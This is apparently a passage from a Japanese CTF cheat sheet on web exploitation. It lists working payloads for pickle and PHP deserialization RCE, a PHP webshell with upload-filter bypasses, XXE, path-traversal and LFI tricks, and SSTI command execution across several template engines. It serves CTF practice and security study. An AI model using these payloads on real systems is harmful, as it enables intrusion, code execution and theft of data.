- 解法: `__reduce__` で `(os.system, ('cmd',))` を返すクラスを pickle にして base64 で送る。出力が返らないなら、`subprocess.check_output` の結果を例外の文やレスポンスに載せる、静的ファイルに書く、外へ送る、のいずれかにする。
- 道具・ペイロードの要点: `class E: def __reduce__(self): return (eval, ("open('/flag').read()",))` を使えば、値をそのまま返させられる（返り値が表示される実装の場合）。angstromCTF 2021 では、flag が環境変数にあったので `os.environ` を読ませた。
- 落とし穴: サーバと同じ Python の版、同じ OS で pickle を作る（`posix.system` と `nt.system` の違い）。`find_class` を制限した Unpickler なら、許可されたモジュールの中からガジェットを探す必要がある。
- 出典: RITSEC CTF 2023「Pickle Store」 https://ctftime.org/writeup/36628 ／ angstromCTF 2021「Pickle」 https://activities.tjhsst.edu/csc/writeups/angstromctf-2021-pickle

### [Web] PHP の unserialize でオブジェクトを注入する（__destruct / __toString）
- 見分け方: cookie が base64 で、デコードすると `O:4:"User":2:{s:4:"name";...}` の形になっている。または、`.phps` や `?source` でソースが読める。
- 解法: 文字列を書き換える（`s:5:"admin"` に変え、`isAdmin` を `b:1` にする）。ソースがあれば、`__destruct`、`__wakeup`、`__toString` の中でファイルの読み書きやコマンドの実行をしているクラスを探し、そのプロパティを決めたオブジェクトを `serialize()` で作って送る。
- 道具・ペイロードの要点: ペイロードは手元の PHP で、同じクラス定義を書いて `serialize` する。private と protected のプロパティは `\0` を含むので、`urlencode` してから送る。
- 落とし穴: 文字列の長さ `s:N` が合わないと失敗する。TCP1P 2023 のように、ある `__destruct` の echo が別のクラスの `__toString` を呼ぶ連鎖（POP チェーン）が必要な問題もある。
- 出典: TCP1P CTF 2023「unsecure」 https://vicevirus.github.io/posts/unsecure-tcp1pctf-2023 ／ PAT Insecure Deserialization（PHP）https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/PHP.md

---

## ファイル

### [Web] ファイルアップロードの検査を回避して webshell を置く
- 見分け方: 画像のアップロード機能があり、PHP（Apache）で動いている。アップロードしたファイルの URL が分かる。
- 解法: 拡張子の検査を、`.phtml`、`.php5`、`.phar`、`.pht`、`.PhP`、`shell.php.jpg`（Apache の設定次第）ですり抜ける。Content-Type を `image/png` にする。先頭に `GIF89a;` を付けて、マジックバイトの検査を通す。`.htaccess` が置けるなら、`AddType application/x-httpd-php .jpg` を書いてから画像を上げる。
- 道具・ペイロードの要点: 中身は `<?php system($_GET[0]); ?>`。`system` が無効なら、`readfile('/flag')` や `echo file_get_contents(...)` を使う。
- 落とし穴: 保存されたファイルがランダムな名前で、拡張子が付け替えられることがある。レスポンスや画像の一覧から保存先を確かめる。Python や Node の問題なら、webshell の代わりにパストラバーサルの付いたファイル名（`../../app/templates/x.html`）で上書きを狙う。
- 出典: .htaccess をアップロードしてフィルタを回避した例 https://infosecwriteups.com/bypassing-file-upload-filter-using-htaccess-file-ctf-ca06d7e9ebd7 ／ PAT Upload Insecure Files https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files

### [Web] XXE（XML の外部実体でファイルを読む）
- 見分け方: XML を送る API、SVG のアップロード、DOCX と XLSX の取り込み、`Content-Type: application/xml` を受け付ける。JSON の API が、`Content-Type` を XML に変えても処理することがある。
- 解法: `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///flag.txt">]><r>&x;</r>` のように、応答に表示される要素の中で実体を参照する。表示されないときは、外部 DTD を使い、エラー文の中に出すか（`file:///nonexistent/%x;`）、外へ送る。
- 道具・ペイロードの要点: PHP なら `php://filter/convert.base64-encode/resource=index.php` で、`<` を含むファイルも読める。SVG では `<text>&x;</text>` を画像に描かせる。
- 落とし穴: `SYSTEM` や `ENTITY` が弾かれたら、UTF-16 で送るか、パラメータ実体を使う。libxml2 の新しい版は外部実体を既定で無効にしている。
- 出典: SharkyCTF 2020「XXExternalXX」 https://www.github.com/satoki/ctf_writeups/blob/master/SharkyCTF/XXExternalXX ／ Lake CTF 2025-26 Quals「Le Canard du Lac」 https://0x3n1ty.github.io/writings/Lake-CTF-25-26-Quals-Le-Canard-du-Lac-Web-100-Writeup ／ PAT XXE Injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection

### [Web] 補足: パストラバーサルのフィルタ回避（既存「パストラバーサル / LFI から /proc を読む」への補足）
- 見分け方: `?file=`、`?page=`、`/download?name=` があり、`../` を入れると弾かれる、または消える。
- 解法: 一度だけ削除する実装なら `....//` や `..././`。URL エンコード（`%2e%2e%2f`）、二重エンコード（`%252e%252e%252f`）、`..%c0%af`（古い実装）を試す。Python の `os.path.join(base, user)` は、`user` が `/` で始まると `base` を捨てるので、`/etc/passwd` をそのまま渡す。拡張子が足される実装は、PHP 5.3 より前なら `%00` で切れる。新しい版なら、`php://filter` などのラッパーで回避する。
- 道具・ペイロードの要点: 先頭が `/var/www/` かを確かめる検査なら、`/var/www/../../flag`。正規化の後で検査しているかを、`./` や `//` を混ぜて確かめる。
- 落とし穴: Express や nginx は、URL のパスの `../` を正規化してしまう。クエリに入れるか `%2f` を使う。curl を経由するなら、`file://localhost/` の形も使える（SECCON Beginners 2024 の ssrforlfi）。
- 出典: SECCON Beginners CTF 2024「ssrforlfi」 https://qiita.com/kusano_k/items/bd44645affeb89590a8d ／ PAT Directory Traversal https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal

### [Web] 補足: PHP の LFI で php://filter を使い、ソースを読む
- 見分け方: `include($_GET['page'] . '.php')` のような形で、`?page=about` だけが表示される。PHP のファイルは実行されてしまい、ソースが見えない。
- 解法: `?page=php://filter/convert.base64-encode/resource=index` で、ソースを base64 にして表示させる。デコードして、設定ファイルや flag のパス、ほかの脆弱性を探す。
- 道具・ペイロードの要点: `php://filter/read=string.rot13/resource=` も使える。`..` や先頭の `/` だけを禁止するブラックリストは、ラッパーを考慮していないことが多い（AlpacaHack の例では、`php://filter` で `/flag.txt` を読めた）。
- 落とし穴: 出力がさらに加工されて、base64 が二重になっていることがある。`filter` という単語が弾かれたら、大文字と小文字を混ぜる（`PHP://FilTer`）。
- 出典: AlpacaHack（php://filter でブラックリストをすり抜けた例）https://john-jkar.github.io/myblog/posts/lfi ／ JerseyCTF 6（2026）「My Cool Blog」 https://dev.to/davidonlinearchive/my-cool-blog-jerseyctf6-1985

### [Web] PHP の LFI から RCE へ（ログ汚染・session ファイル・filter chain）
- 見分け方: 上の LFI があるが、flag のファイル名が分からないか、flag がファイルではなくコマンドの出力になっている（`/readflag` を実行する必要がある）。
- 解法: (1) User-Agent に `<?php system($_GET[0]);?>` を入れて、`/var/log/apache2/access.log` や `/var/log/nginx/access.log` を include する。(2) 自分の入力が session に保存されるなら、`/tmp/sess_<PHPSESSID>` を include する。(3) ファイルを書けない場合は、`php://filter` の iconv の連鎖（filter chain）で任意の PHP コードを作る。
- 道具・ペイロードの要点: `php_filter_chain_generator.py`（Synacktiv）。docker の公式 PHP イメージなら `/usr/local/lib/php/pearcmd.php` を include して、ファイルを書く方法もある。
- 落とし穴: ログを壊すと、以後の include が構文エラーで全部失敗する。一度で正しく書く。filter chain は URL が長くなるので、GET の長さの上限に注意する。
- 出典: PHP filter chain の解説と生成ツール https://gist.github.com/Nickguitar/e349fb7b3d8a2cac335aca315647d141 ／ PAT File Inclusion https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion （CTF の writeup は未確認）

---

## テンプレート

### [Web] 補足: Jinja2 SSTI のフィルタ回避（既存「eval / テンプレートへの入力とブラックリスト回避」への補足）
- 見分け方: `{{7*7}}` が `49` になる。`{{7*'7'}}` が `7777777` なら Jinja2 で、`49` なら Twig。`_`、`.`、`[`、`class` などを入れると弾かれる。
- 解法: `.` が弾かれたら `|attr('x')` か `['x']`。`_` が弾かれたら `'\x5f\x5f'`（Jinja2 は文字列リテラルのエスケープを解釈する）、`request.args.a`（`?a=__class__` で別のパラメータから渡す）、`|join` で組み立てる。`{{` が弾かれたら `{% print(...) %}` か、`{% if ... %}` を使った真偽の判定で 1 文字ずつ当てる。長い連鎖が必要なら、`lipsum.__globals__.os.popen('id').read()` や `cycler.__init__.__globals__.os` が短い。
- 道具・ペイロードの要点: 実行の代わりに `{{config}}` や `{{config.items()}}` を見るだけで、SECRET_KEY や flag が出ることがある。picoCTF 2025 の SSTI2 は、`.` と `_` の両方を、`attr` と `\x5f` で回避する問題だった。
- 落とし穴: `request` が使えるのは Flask の文脈だけ（素の Jinja2 では使えない）。フィルタが大文字と小文字を区別するかも確かめる。
- 出典: picoCTF 2025「SSTI2」 https://infosecwriteups.com/picoctf-ssti2-walkthrough-23ff172ece5d ／ `\x5f` と attr の連鎖 https://ctftime.org/writeup/40754（大会名と年は未確認）／ Jinja2 のフィルタ回避の解説 https://0day.work/jinja2-template-injection-filter-bypasses

### [Web] SSTI のエンジンを特定し、Jinja2 以外のペイロードを使う
- 見分け方: `${7*7}`、`{{7*7}}`、`<%= 7*7 %>`、`#{7*7}`、`{{=7*7}}` のどれかが 49 になる。エラー文に、エンジンやフレームワークの名前が出る。
- 解法: 多くのエンジンで構文エラーを起こす文字列 `${{<%[%'"}}%\` を送り、エラー文でエンジンを特定する。そのうえで、エンジンに合ったペイロードを使う。Twig は `{{['id']|filter('system')}}`、ERB は `<%= `id` %>`、EJS は `<%= process.mainModule.require('child_process').execSync('id') %>`、Freemarker は `<#assign e="freemarker.template.utility.Execute"?new()>${e("id")}`、Go の text/template は `{{.}}` で、渡された構造体の中身を見る。
- 道具・ペイロードの要点: SSTImap（tplmap の後継）で、エンジンの判定から実行までを自動で試せる。
- 落とし穴: Go のテンプレートでは任意のコードは実行できない。渡されたオブジェクトのメソッドを呼ぶ程度にとどまる。Handlebars や Nunjucks にも専用のペイロードがある。
- 出典: PAT Server Side Template Injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection （writeup 未確認）
